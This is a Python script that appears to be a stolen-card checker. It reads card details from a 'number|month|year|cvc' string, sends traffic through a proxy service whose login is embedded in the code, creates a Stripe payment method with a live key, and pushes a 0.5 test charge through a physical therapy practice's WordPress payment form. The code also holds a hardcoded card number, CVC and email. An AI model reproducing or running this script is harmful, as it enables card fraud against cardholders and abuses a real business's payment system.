import requests,re
import random
from proxy import reqproxy, make_request
def Tele(ccx):
	proxy_str = "brd.superproxy.io:33335 --proxy-user brd-customer-hl_e9ab344d-zone-datacenter_proxy1:u99qls1wxkzg"
	session, ip = reqproxy(proxy_str)
	#print(f"IP Address: {ip}")
	ccx=ccx.strip()
	n = ccx.split("|")[0]
	mm = ccx.split("|")[1]
	yy = ccx.split("|")[2]
	cvc = ccx.split("|")[3]
	if "20" in yy:#Mo3gza
		yy = yy.split("20")[1]
	r = requests.session()
	
	random_amount1 = random.randint(1, 4)
	random_amount2 = random.randint(1, 99)

	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'en-US,en;q=0.9',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-site',
	    'user-agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
	}
	
	data = f'type=card&billing_details[name]=Sakura&card[number]=4693080251087884&card[cvc]=872&card[exp_month]=07&card[exp_year]=27&guid=NA&muid=NA&sid=NA&payment_user_agent=stripe.js%2F384cf3d9a5%3B+stripe-js-v3%2F384cf3d9a5%3B+card-element&key=pk_live_51HS2e7IM93QTW3d6EuHHNKQ2lAFoP1sepEHzJ7l1NWvDr7q2vEbmp3v5GM6gwdtgmO3HnEQ3JGeWtZJNXiNEd97M0067w1jUqv'
	
	response = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data)
	
	pm = response.json()['id']
	
	headers = {
	    'Accept': 'application/json, text/javascript, */*; q=0.01',
	    'Accept-Language': 'en-US,en;q=0.9',
	    'Connection': 'keep-alive',
	    'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
	    'Origin': 'https://farmingdalephysicaltherapywest.com',
	    'Referer': 'https://farmingdalephysicaltherapywest.com/make-payment/',
	    'Sec-Fetch-Dest': 'empty',
	    'Sec-Fetch-Mode': 'cors',
	    'Sec-Fetch-Site': 'same-origin',
	    'User-Agent': 'Mozilla/5.0 (Linux; Android 14; Infinix X6833B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
	    'X-Requested-With': 'XMLHttpRequest',
	    'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	data = {
	    'action': 'wp_full_stripe_inline_payment_charge',
	    'wpfs-form-name': 'Payment-Form',
	    'wpfs-form-get-parameters': '%7B%7D',
	    'wpfs-custom-amount-unique': '0.5',
	    'wpfs-custom-input[]': '1',
	    'wpfs-card-holder-email': 'nanndaw150@gmail.com',
	    'wpfs-card-holder-name': 'Sakura',
	    'wpfs-stripe-payment-method-id': f'{pm}',
	}
	
	response = requests.post(
	    'https://farmingdalephysicaltherapywest.com/wp-admin/admin-ajax.php',
	    headers=headers,
	    data=data,
	)
	
	result = response.json()['message']
	
	return result